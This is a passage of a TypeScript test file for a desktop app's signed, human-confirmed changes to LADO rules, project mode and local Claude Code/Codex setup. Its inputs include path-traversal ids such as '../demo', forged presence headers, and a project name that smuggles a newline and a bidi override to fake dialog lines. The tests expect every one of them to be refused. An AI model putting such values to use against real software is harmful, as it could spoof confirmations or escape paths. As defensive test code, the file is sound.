			rule: () => json(200, { rule: operationRule({ operation: "enforce", observedRuns: 0, observedHeads: 0, version: 5 }), versions: [] }),
			patch: () => json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: observing }),
		});
		await expect(changeRule({ ruleId: RULE, operation: { mode: "observe" } })).resolves.toEqual({ status: "changed", rule: observing });
		expect(dialogOptions(dialog).detail).toContain("Operation mode: Enforce → Observe");
		expect(dialogOptions(dialog).detail).toContain("Runs: 0 · heads: 0");
		expectSigned(calls[1]!, "PATCH", `{"baseVersion":5,"operation":{"mode":"observe"}}`);
	});

	it("sends nothing when the human cancels or nothing would change", async () => {
		const cancelled = setup({}, routes());
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.changeRule({ ruleId: RULE, operation: { mode: "enforce" } })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET"]);

		const same = setup({}, routes());
		await expect(same.changeRule({ ruleId: RULE, operation: { mode: "observe" } })).resolves.toEqual({
			status: "changed",
			rule: operationRule(),
		});
		expect(same.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(same.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses a mode or a rule id it does not know before asking the daemon", async () => {
		for (const input of [
			{ ruleId: RULE, operation: { mode: "off" } },
			{ ruleId: RULE, operation: {} },
			{ ruleId: RULE, operation: "enforce" },
			{ ruleId: "", operation: { mode: "enforce" } },
			{ ruleId: "../x", operation: { mode: "enforce" } },
			{ operation: { mode: "enforce" } },
		]) {
			const { changeRule, dialog, fetch } = setup({}, routes());
			await expect(changeRule(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_RULE_OPERATION_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("refuses a rule the daemon gives no operation mode, such as a protected one", async () => {
		const withoutMode = operationRule();
		delete (withoutMode as Record<string, unknown>).operation;
		for (const answer of [withoutMode, operationRule({ protected: true }), { ...ceilingRule(), id: RULE }]) {
			const { changeRule, calls, dialog } = setup({}, { rule: () => json(200, { rule: answer, versions: [] }) });
			await expect(changeRule({ ruleId: RULE, operation: { mode: "enforce" } })).resolves.toMatchObject({
				status: "error",
				code: "LADO_RULE_OPERATION_INVALID",
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
		}
		// An answer about another rule, or one it cannot read, is not this rule's.
		for (const answer of [operationRule({ id: "team.rule" }), operationRule({ operation: "sometimes" as never })]) {
			const { changeRule, dialog } = setup({}, { rule: () => json(200, { rule: answer, versions: [] }) });
			await expect(changeRule({ ruleId: RULE, operation: { mode: "enforce" } })).resolves.toMatchObject({
				status: "error",
				code: UNREADABLE,
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const { changeRule } = setup({}, {
			...routes(),
			patch: () =>
				json(400, {
					error: "bad_request",
					code: "LADO_RULE_OPERATION_INVALID",
					message: "This rule has no operation mode.",
				}),
		});
		await expect(changeRule({ ruleId: RULE, operation: { mode: "enforce" } })).resolves.toMatchObject({
			status: "error",
			code: "LADO_RULE_OPERATION_INVALID",
		});
	});

	it("words the change from main's catalog in the current language", async () => {
		const { changeRule, dialog } = setup({ locale: () => "ko" }, routes());
		await changeRule({ ruleId: RULE, operation: { mode: "enforce" } });
		const ko = trayCatalogs.ko;
		const detail = dialogOptions(dialog).detail ?? "";
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.ruleChangeTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.change"]],
		});
		expect(detail).toContain(
			ko["lado.presence.operationChangeDetail"]
				.replace("{{rule}}", "Korean commit messages")
				.replace("{{from}}", ko["lado.presence.operation.observe"])
				.replace("{{to}}", ko["lado.presence.operation.enforce"]),
		);
		expect(detail).toContain(ko["lado.presence.operationObserved"].replace("{{runs}}", "3").replace("{{heads}}", "7"));
		expect(detail).toContain(ko["lado.presence.operationReapprove"]);
		expect(detail).not.toMatch(/\{\{|\}\}|lado\.presence/);
	});
});

describe("turning LADO mode off", () => {
	const settingsPath = "/api/v1/lado/projects/demo/settings";

	it("reads the project from the daemon, confirms, then signs the change", async () => {
		const { setMode, calls, dialog, window } = setup();
		// The renderer cannot name the project for the dialog or add headers.
		const result = await setMode({
			projectId: "demo",
			ladoMode: false,
			name: "Some other project",
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "changed", settings: settingsResponse(false) });
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Turn off LADO mode for Demo app?",
				// What turning it off allows, then what happens to the queue and the runs.
				detail:
					"Project ID: demo\n\nAfter that, this project's workers can start without an approved plan. " +
					"Queued tasks wait until it is on again; running workers keep running.",
				buttons: ["Cancel", "Turn off"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${settingsPath}`],
			["GET", `${BASE}/api/v1/projects/demo`],
			["PUT", `${BASE}${settingsPath}`],
		]);
		expectSigned(calls[2]!, "PUT", `{"ladoMode":false}`);
	});

	it("sends nothing when the human cancels or the mode is already off", async () => {
		const cancelled = setup();
		cancelled.dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(cancelled.setMode({ projectId: "demo", ladoMode: false })).resolves.toEqual({ status: "cancelled" });
		expect(cancelled.calls.map(({ init }) => init.method)).toEqual(["GET", "GET"]);

		const off = setup({}, { settings: () => json(200, settingsResponse(false)) });
		await expect(off.setMode({ projectId: "demo", ladoMode: false })).resolves.toEqual({
			status: "changed",
			settings: settingsResponse(false),
		});
		expect(off.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(off.calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses to turn LADO mode on, which the renderer does itself", async () => {
		for (const input of [{ projectId: "demo", ladoMode: true }, { projectId: "demo" }, { projectId: "demo", ladoMode: "false" }]) {
			const { setMode, dialog, fetch } = setup();
			await expect(setMode(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_MODE_CHANGE_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("refuses an untrusted sender and an invalid project id", async () => {
		const untrusted = setup();
		await expect(untrusted.setMode({ projectId: "demo", ladoMode: false }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
		expect(untrusted.dialog.showMessageBox).not.toHaveBeenCalled();

		for (const projectId of [undefined, 7, "", "../demo", "a..b", "-demo", "de mo", "demo/x", "demo?x", "x".repeat(256)]) {
			const { setMode, dialog, fetch } = setup();
			await expect(setMode({ projectId, ladoMode: false }), String(projectId)).resolves.toMatchObject({
				status: "error",
				code: "LADO_PROJECT_ID_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask when the daemon's answers about the project cannot be read", async () => {
		const unreadable: [string, Routes, string | undefined][] = [
			[
				"an unknown project",
				{ settings: () => json(404, { error: "not_found", code: "PROJECT_NOT_FOUND", message: "Unknown project" }) },
				"PROJECT_NOT_FOUND",
			],
			["another project's settings", { settings: () => json(200, { ...settingsResponse(), projectId: "other" }) }, UNREADABLE],
			["settings without a mode", { settings: () => json(200, { projectId: "demo", maxConcurrent: 1 }) }, UNREADABLE],
			["another project", { project: () => json(200, { status: "ok", project: { ...projectResponse().project, id: "other" } }) }, UNREADABLE],
			["an unreachable daemon", { project: () => Promise.reject(new TypeError("fetch failed")) }, "SERVICE_UNAVAILABLE"],
		];
		for (const [name, routes, code] of unreadable) {
			const { setMode, calls, dialog } = setup({}, routes);
			const result = await setMode({ projectId: "demo", ladoMode: false });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.every(({ init }) => init.method === "GET"), name).toBe(true);
		}
	});

	it("returns the daemon's refusal of the change", async () => {
		const { setMode } = setup({}, {
			put: () =>
				json(403, {
					error: "forbidden",
					code: "LADO_PRESENCE_EXPIRED",
					message: "The confirmation expired. Approve again in the AO desktop app.",
				}),
		});
		await expect(setMode({ projectId: "demo", ladoMode: false })).resolves.toEqual({
			status: "error",
			code: "LADO_PRESENCE_EXPIRED",
			message: "The confirmation expired. Approve again in the AO desktop app.",
		});
	});

	it("names the project ID and what turning the mode off allows, in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { setMode, dialog } = setup({ locale: () => locale });
			await setMode({ projectId: "demo", ladoMode: false });
			const detail = dialogOptions(dialog).detail ?? "";
			expect(detail, locale).toBe(trayCatalogs[locale]["lado.presence.modeOffDetail"].replace("{{id}}", "demo"));
			// "ID", not "id", whatever the language.
			expect(detail.split("\n")[0], locale).toMatch(/\bID\b|-ID\b/);
		}
		expect(trayCatalogs.ko["lado.presence.modeOffDetail"]).toBe(
			"프로젝트 ID: {{id}}\n\n그 뒤로 이 프로젝트의 워커는 승인한 계획 없이도 시작할 수 있습니다. " +
				"대기열의 작업은 LADO 모드를 다시 켤 때까지 기다리고, 실행 중인 워커는 계속 실행됩니다.",
		);
	});

	it("keeps a project name from faking the dialog's lines, in the current language", async () => {
		const name = "Demo\nProject ID: other\u202e";
		const { setMode, dialog } = setup({ locale: () => "ko" }, { project: () => json(200, projectResponse(name)) });
		await setMode({ projectId: "demo", ladoMode: false });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.modeOffTitle"].replace("{{project}}", "Demo Project ID: other"),
			detail: ko["lado.presence.modeOffDetail"].replace("{{id}}", "demo"),
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.turnOff"]],
		});
		expect(dialogOptions(dialog).message).not.toBe(trayCatalogs.en["lado.presence.modeOffTitle"]);
	});
});

// LADO fork: adoption moves the developer's own setup out of the tools'
// folders, so only the human may start it (step 7 plan §14).
describe("adopting local setup", () => {
	const adoptionsPath = "/api/v1/lado/setup/adoptions";
	const previewBody = JSON.stringify({ entries: setupEntries, dryRun: true });
	const adoptBody = JSON.stringify({ entries: setupEntries, planSha256: PLAN_SHA });

	it("previews the entries itself, names what moves, then signs that plan", async () => {
		const { adoptSetup, calls, dialog, window } = setup();
		// The renderer cannot pick the plan, add fields to an entry or add headers.
		const result = await adoptSetup({
			entries: setupEntries.map((entry) => ({ ...entry, managedPath: "/elsewhere" })),
			planSha256: "f".repeat(64),
			headers: { [LADO_PRESENCE_HEADER]: "v1.forged" },
		});

		expect(result).toEqual({ status: "adopted", adoption: adopted });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${adoptionsPath}`],
			["POST", `${BASE}${adoptionsPath}`],
		]);
		expectUnsigned(calls[0]!, "POST", previewBody);
		expectSigned(calls[1]!, "POST", adoptBody);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Adopt this local setup?",
				detail:
					"Items to move: Claude Code 2, Codex 1\nLeft in place: 1\nplan sha256 eeeeeeeeeeee\n\n" +
					"Claude Code and Codex used outside this app no longer load the moved items. A backup is kept, and Restore puts them back.",
				buttons: ["Cancel", "Adopt"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
	});

	it("sends nothing when the human cancels", async () => {
		const { adoptSetup, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(adoptSetup({ entries: setupEntries })).resolves.toEqual({ status: "cancelled" });
		expect(calls).toHaveLength(1);
		expectUnsigned(calls[0]!, "POST", previewBody);
	});

	it("refuses entries the daemon does not take, before asking it anything", async () => {
		const entry = setupEntries[0]!;
		for (const input of [
			null,
			{},
			{ entries: [] },
			{ entries: "skills/review" },
			{ entries: [{ ...entry, tool: "cursor" }] },
			{ entries: [{ ...entry, kind: "plugin" }] },
			{ entries: [{ ...entry, action: "delete" }] },
			{ entries: [{ ...entry, name: "" }] },
			{ entries: [{ ...entry, name: 7 }] },
			{ entries: [{ ...entry, name: "x".repeat(1025) }] },
			{ entries: [{ tool: entry.tool, kind: entry.kind, name: entry.name }] },
			{ entries: Array.from({ length: 501 }, (_, i) => ({ ...entry, name: `skill-${i}` })) },
		]) {
			const { adoptSetup, dialog, fetch } = setup();
			await expect(adoptSetup(input), JSON.stringify(input).slice(0, 80)).resolves.toMatchObject({
				status: "error",
				code: "LADO_SETUP_ADOPTION_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
	});

	it("does not ask about a command it cannot rewrite, and counts the other blocking conflicts", async () => {
		const moved = adoptionPreview({
			conflicts: [
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_GIT", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "warning" },
				{
					acceptanceId: "",
					code: "LADO_SETUP_HOOK_PATH_MOVED",
					contentSha256: "",
					detail: "Stop hooks/check.sh",
					details: { event: "Stop", path: "hooks/check.sh" },
					itemId: "",
					path: "/home/dev/.claude/settings.json#hooks",
					severity: "blocking",
				},
			],
		});
		const refused = setup({}, { adoptPreview: () => json(200, moved) });
		await expect(refused.adoptSetup({ entries: setupEntries })).resolves.toEqual({
			status: "error",
			code: "LADO_SETUP_HOOK_PATH_MOVED",
			message:
				"A command names a file that would move, and LADO cannot rewrite it. Move the setting that holds it too, or keep the file in place.",
			details: { event: "Stop", path: "hooks/check.sh" },
		});
		expect(refused.dialog.showMessageBox).not.toHaveBeenCalled();
		expect(refused.calls).toHaveLength(1);

		// A setting left in place that names a moved file stops it the same way.
		const inPlace = adoptionPreview({
			conflicts: [
				{
					acceptanceId: "",
					code: "LADO_SETUP_PATH_USED_IN_PLACE",
					contentSha256: "",
					detail: "",
					details: { key: "env.HELPER", path: "bin/helper.sh", origin: "/home/dev/.claude/settings.json#env" },
					itemId: "",
					path: "/home/dev/.claude/settings.json#env",
					severity: "blocking",
				},
			],
		});
		const stopped = setup({}, { adoptPreview: () => json(200, inPlace) });
		await expect(stopped.adoptSetup({ entries: setupEntries })).resolves.toMatchObject({
			status: "error",
			code: "LADO_SETUP_PATH_USED_IN_PLACE",
			details: { key: "env.HELPER", path: "bin/helper.sh" },
		});
		expect(stopped.dialog.showMessageBox).not.toHaveBeenCalled();

		// The same setup left in place has these too, and adopted it can be turned off or fixed.
		const blocked = adoptionPreview({
			conflicts: [
				{ acceptanceId: "", code: "LADO_SETUP_MCP_NAME_TAKEN", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "blocking" },
				{ acceptanceId: "", code: "LADO_SETUP_DENIES_AO", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "blocking" },
				{ acceptanceId: "", code: "LADO_SETUP_HOOK_SHARES_AO_EVENT", contentSha256: "", detail: "", details: {}, itemId: "", path: "", severity: "info" },
			],
		});
		const counted = setup({}, { adoptPreview: () => json(200, blocked) });
		await expect(counted.adoptSetup({ entries: setupEntries })).resolves.toEqual({ status: "adopted", adoption: adopted });
		expect(dialogOptions(counted.dialog).detail?.split("\n\n").slice(-1)).toEqual([
			"Blocking conflicts: 2. LADO tasks stay blocked until you turn off or fix the items that cause them.",
		]);
		expectSigned(counted.calls[1]!, "POST", adoptBody);
	});

	it("does not ask about an adoption the daemon would refuse", async () => {
		const kept = setupEntries.map((entry) => ({ ...entry, action: "keep" as const }));
		const refusals: [string, ReturnType<typeof adoptionPreview>, unknown[], string, Record<string, unknown> | undefined][] = [
			["nothing moves", adoptionPreview({}, kept), kept, "LADO_SETUP_ADOPTION_INVALID", undefined],
			[
				"an unverified OS",
				adoptionPreview({
					os: "darwin",
					preconditions: { ok: false, os: "darwin", processes: [], processesIgnored: false, sessions: [], unverified: ["claude-code", "codex"] },
				}),
				setupEntries,
				"LADO_SETUP_OS_UNVERIFIED",
				{ os: "darwin", tools: ["claude-code", "codex"] },
			],
			[
				"running tools",
				adoptionPreview({
					preconditions: {
						ok: false,
						os: "linux",
						processes: [{ name: "codex", pid: 4242, tool: "codex" }],
						processesIgnored: false,
						sessions: [{ id: "demo-7", tool: "claude-code" }],
						unverified: [],
					},
				}),
				setupEntries,
				"LADO_SETUP_TOOL_RUNNING",
				{ sessions: [{ id: "demo-7", tool: "claude-code" }], processes: [{ name: "codex", pid: 4242, tool: "codex" }] },
			],
		];
		for (const [name, preview, entries, code, details] of refusals) {
			const { adoptSetup, calls, dialog } = setup({}, { adoptPreview: () => json(200, preview) });
			const result = await adoptSetup({ entries });
			expect(result, name).toMatchObject({ status: "error", code });
			if (details) expect(result, name).toMatchObject({ details });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls, name).toHaveLength(1);
		}
	});

	it("does not ask when the preview cannot be read as the entries asked for", async () => {
		const [first, second, third] = setupEntries;
		const unreadable: [string, Route, string | undefined][] = [
			[
				"a refused entry",
				() => json(400, { error: "bad_request", code: "LADO_SETUP_NOT_ADOPTABLE", message: "LADO cannot adopt this entry.", details: { reason: "symlink" } }),
				"LADO_SETUP_NOT_ADOPTABLE",
			],
			["no plan hash", () => json(200, adoptionPreview({ planSha256: "" })), UNREADABLE],
			["a short plan hash", () => json(200, adoptionPreview({ planSha256: "e".repeat(63) })), UNREADABLE],
			["a missing entry", () => json(200, adoptionPreview({}, [first!, second!, third!])), UNREADABLE],
			["another action", () => json(200, adoptionPreview({}, setupEntries.map((entry) => ({ ...entry, action: "move" as const })))), UNREADABLE],
			["an entry twice", () => json(200, adoptionPreview({}, [first!, first!, second!, third!])), UNREADABLE],
			["no preconditions", () => json(200, { ...adoptionPreview(), preview: { ...adoptionPreview().preview, preconditions: undefined } }), UNREADABLE],
			["an unreachable daemon", () => Promise.reject(new TypeError("fetch failed")), "SERVICE_UNAVAILABLE"],
		];
		for (const [name, adoptPreview, code] of unreadable) {
			const { adoptSetup, calls, dialog } = setup({}, { adoptPreview });
			const result = await adoptSetup({ entries: setupEntries });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls, name).toHaveLength(1);
		}
	});

	it("returns the daemon's refusal of the adoption", async () => {
		const { adoptSetup } = setup({}, {
			adopt: () =>
				json(500, {
					error: "internal",
					code: "LADO_SETUP_ADOPTION_FAILED",
					message: "The adoption stopped while removing originals.",
					details: { stage: "remove", adoption: "adoption-1", state: "partial" },
				}),
		});
		await expect(adoptSetup({ entries: setupEntries })).resolves.toEqual({
			status: "error",
			code: "LADO_SETUP_ADOPTION_FAILED",
			message: "The adoption stopped while removing originals.",
			details: { stage: "remove", adoption: "adoption-1", state: "partial" },
		});
	});

	it("words the adoption from main's catalog in the current language", async () => {
		const { adoptSetup, dialog } = setup({ locale: () => "ko" });
		await adoptSetup({ entries: setupEntries });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.setupAdoptTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.setupAdopt"]],
			detail: ko["lado.presence.setupAdoptDetail"]
				.replace("{{claude}}", "2")
				.replace("{{codex}}", "1")
				.replace("{{kept}}", "1")
				.replace("{{sha}}", "eeeeeeeeeeee"),
		});
		expect(dialogOptions(dialog).message).not.toBe(trayCatalogs.en["lado.presence.setupAdoptTitle"]);
	});
});

describe("restoring local setup", () => {
	const adoptionPath = "/api/v1/lado/setup/adoptions/adoption-1";
	const adoptedAt = (locale: string) =>
		new Intl.DateTimeFormat(locale, { dateStyle: "medium", timeStyle: "short" }).format(new Date("2026-10-26T00:00:00Z"));

	it("reads the adoption, names how many items go back, then signs the restore", async () => {
		const { restoreSetup, calls, dialog, window } = setup();
		// The renderer cannot add a body or headers.
		const result = await restoreSetup({ adoptionId: "adoption-1", body: "{}", headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "restored", restore: restored });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${adoptionPath}`],
			["POST", `${BASE}${adoptionPath}/restore`],
		]);
		// The daemon checks the proof against an empty body.
		expectSigned(calls[1]!, "POST", "");
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Restore this adoption?",
				// When the adoption ran, as the app's language writes it, not its id.
				detail:
					`Adopted: ${adoptedAt("en")}\nItems to put back where they were: 3\n\n` +
					"Where something new is at a path now, the original goes beside it. Sessions AO starts no longer get these items.",
				buttons: ["Cancel", "Restore"],
			}),
		);
	});

	it("counts what an adoption interrupted before it recorded its items moved", async () => {
		const entry = (name: string, action: "move" | "keep") =>
			({ action, kind: "skill", name, path: `skills/${name}`, root: "claude_dir", sha256: SHA, size: 1, tool: "claude-code", type: "dir" }) as const;
		const interrupted = { ...adoptionDetail({ itemCount: 0, state: "partial" }), items: [], backup: [entry("a", "move"), entry("b", "keep"), entry("c", "move")] };
		const { restoreSetup, dialog } = setup({}, { adoption: () => json(200, interrupted) });
		await expect(restoreSetup({ adoptionId: "adoption-1" })).resolves.toMatchObject({ status: "restored" });
		expect(dialogOptions(dialog).detail?.split("\n")[1]).toBe("Items to put back where they were: 2");
	});

	it("sends nothing when the human cancels", async () => {
		const { restoreSetup, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(restoreSetup({ adoptionId: "adoption-1" })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ init }) => init.method)).toEqual(["GET"]);
	});

	it("refuses an invalid adoption id and an untrusted sender", async () => {
		for (const input of [null, {}, { adoptionId: 7 }, { adoptionId: "" }, { adoptionId: "../adoption-1" }, { adoptionId: "x".repeat(129) }]) {
			const { restoreSetup, dialog, fetch } = setup();
			await expect(restoreSetup(input), JSON.stringify(input)).resolves.toMatchObject({
				status: "error",
				code: "LADO_SETUP_ADOPTION_ID_INVALID",
			});
			expect(fetch).not.toHaveBeenCalled();
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
		}
		const untrusted = setup();
		await expect(untrusted.restoreSetup({ adoptionId: "adoption-1" }, { id: 99 })).resolves.toMatchObject({
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();
	});

	it("does not ask about a restore the daemon would refuse or an answer it cannot read", async () => {
		const refusals: [string, Route, string | undefined, Record<string, unknown> | undefined][] = [
			[
				"a restored adoption",
				() => json(200, adoptionDetail({ restoredAt: "2026-10-26T01:00:00Z" })),
				"LADO_SETUP_ALREADY_RESTORED",
				{ adoption: "adoption-1" },
			],
			["an unreadable backup", () => json(200, adoptionDetail({}, false)), "LADO_SETUP_RESTORE_FAILED", { adoption: "adoption-1", stage: "manifest" }],
			[
				"an unknown adoption",
				() => json(404, { error: "not_found", code: "LADO_SETUP_NOT_FOUND", message: "LADO has no such adoption." }),
				"LADO_SETUP_NOT_FOUND",
				undefined,
			],
			[
				"the tools running",
				() =>
					json(
						200,
						adoptionDetail({}, true, {
							...nothingRunning,
							ok: false,
							sessions: [{ id: "ses-1", tool: "claude-code" }],
							processes: [{ pid: 42, name: "codex", tool: "codex" }],
						}),
					),
				"LADO_SETUP_TOOL_RUNNING",
				{ sessions: [{ id: "ses-1", tool: "claude-code" }], processes: [{ pid: 42, name: "codex", tool: "codex" }] },
			],
			["another adoption", () => json(200, adoptionDetail({ id: "adoption-2" })), UNREADABLE, undefined],
			["no items", () => json(200, { ...adoptionDetail(), items: undefined }), UNREADABLE, undefined],
		];
		for (const [name, adoption, code, details] of refusals) {
			const { restoreSetup, calls, dialog } = setup({}, { adoption });
			const result = await restoreSetup({ adoptionId: "adoption-1" });
			expect(result, name).toMatchObject({ status: "error" });
			expect(result.status === "error" ? result.code : "", name).toBe(code);
			if (details) expect(result, name).toMatchObject({ details });
			expect(dialog.showMessageBox, name).not.toHaveBeenCalled();
			expect(calls.map(({ init }) => init.method), name).toEqual(["GET"]);
		}
	});

	it("words the restore from main's catalog in the current language", async () => {
		const { restoreSetup, dialog } = setup({ locale: () => "ko" });
		await restoreSetup({ adoptionId: "adoption-1" });
		const ko = trayCatalogs.ko;
		expect(dialogOptions(dialog)).toMatchObject({
			message: ko["lado.presence.setupRestoreTitle"],
			buttons: [ko["lado.presence.cancel"], ko["lado.presence.setupRestore"]],
			detail: ko["lado.presence.setupRestoreDetail"].replace("{{when}}", adoptedAt("ko")).replace("{{count}}", "3"),
		});
	});
});

describe("changing local setup", () => {
	const itemsPath = "/api/v1/lado/setup/items";
	const create = {
		method: "POST",
		path: itemsPath,
		body: { tool: "claude-code", kind: "mcp_server", name: "search", content: { type: "http", url: "https://search" } },
	};
	const createBody = JSON.stringify(create.body);

	it("previews the change, names the item, then signs exactly the request", async () => {
		const { changeSetup, calls, dialog, window } = setup();
		// The renderer cannot add headers; main sends the body it checked.
		const result = await changeSetup({ ...create, headers: { [LADO_PRESENCE_HEADER]: "v1.forged" } });

		expect(result).toEqual({ status: "changed", change: changePreview({ applied: true, actor: "human" }) });
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["POST", `${BASE}${itemsPath}`],
			["POST", `${BASE}${itemsPath}`],
		]);
		expectUnsigned(calls[0]!, "POST", JSON.stringify({ ...create.body, dryRun: true }));
		expectSigned(calls[1]!, "POST", createBody);
		expect(dialog.showMessageBox).toHaveBeenCalledWith(
			window,
			expect.objectContaining({
				type: "question",
				message: "Confirm this local setup change?",
				detail:
					"Claude Code · MCP server · search\nNew item\nchange sha256 777777777777\n\n" +
					"This item can run commands or widen access, so every change to it is confirmed here.",
				buttons: ["Cancel", "Change"],
				defaultId: 0,
				cancelId: 0,
				noLink: true,
			}),
		);
	});

	it("names what each route changes and signs its own body", async () => {
		const cases: [string, Record<string, unknown>, ChangeResponse, string][] = [
			[
				"an edit",
				{ method: "PATCH", path: `${itemsPath}/item-1`, body: { baseVersion: 2, content: { allow: ["Bash(ls)"] } } },
				changePreview({ op: "edit", item: setupItem({ kind: "setting", name: "permissions" }) }),
				"Claude Code · Setting · permissions\nNew version",
			],
			[
				"turning on at Global",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "global", state: "on" } },
				changePreview({ op: "binding", item: setupItem({ kind: "hook_script", name: "check.sh" }) }),
				"Claude Code · Hook script · check.sh\nTurn on at Global",
			],
			[
				"turning on for a project",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "project", scopeId: "demo", state: "force_on" } },
				changePreview({ op: "binding", item: setupItem({ tool: "codex" }) }),
				"Codex · MCP server · search\nTurn on for project demo",
			],
			[
				"turning on for a task",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "task", scopeId: "lado-task-1", state: "force_on" } },
				changePreview({ op: "binding", item: setupItem() }),
				"Claude Code · MCP server · search\nTurn on for task lado-task-1",
			],
			[
				"turning off at Global",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "global", scopeId: "", state: "off" } },
				changePreview({ op: "binding", item: setupItem({ kind: "hook_script", name: "check.sh" }) }),
				"Claude Code · Hook script · check.sh\nTurn off at Global",
			],
			[
				"turning off for a project",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "project", scopeId: "demo", state: "force_off" } },
				changePreview({ op: "binding", item: setupItem() }),
				"Claude Code · MCP server · search\nTurn off for project demo",
			],
			[
				"turning off for a task",
				{ method: "PUT", path: "/api/v1/lado/setup/bindings", body: { itemId: "item-1", scope: "task", scopeId: "lado-task-1", state: "force_off" } },
				changePreview({ op: "binding", item: setupItem() }),
				"Claude Code · MCP server · search\nTurn off for task lado-task-1",
			],
			[
				"keeping drift",
				{ method: "POST", path: `${itemsPath}/item-1/drift`, body: { action: "keep", sha256: DRIFT_SHA } },
				changePreview({ op: "drift_keep", item: setupItem({ kind: "setting", name: "hooks" }) }),
				"Claude Code · Setting · hooks\nKeep the edit made in the managed folder",
			],
		];
		for (const [name, request, preview, lines] of cases) {
			const { changeSetup, calls, dialog } = setup({}, { changePreview: () => json(200, preview) });
			const result = await changeSetup(request);
			expect(result, name).toMatchObject({ status: "changed" });
			expect(dialogOptions(dialog).detail?.split("\n").slice(0, 2).join("\n"), name).toBe(lines);
			expect(calls.map(({ url, init }) => [init.method, new URL(url).pathname]), name).toEqual([
				[request.method, request.path],
				[request.method, request.path],
			]);
			expectUnsigned(calls[0]!, String(request.method), JSON.stringify({ ...(request.body as object), dryRun: true }));
			expectSigned(calls[1]!, String(request.method), JSON.stringify(request.body));
		}
	});

	it("names what inheriting turns the item to, read from the daemon", async () => {
		const cases: [string, Record<string, unknown>, Route, string, string][] = [
			// The project follows Global, which has the item on.
			["a project", { scope: "project", scopeId: "demo" }, () => json(200, { items: [scopeItem()] }), "/api/v1/lado/setup/items?projectId=demo", "Follow Global for project demo, which turns it on"],
			// The task follows its project, which forces the item off.
			["a task", { scope: "task", scopeId: "lado-task-1" }, () => json(200, { items: [scopeItem()] }), "/api/v1/lado/setup/items?taskId=lado-task-1", "Follow the project for task lado-task-1, which turns it off"],
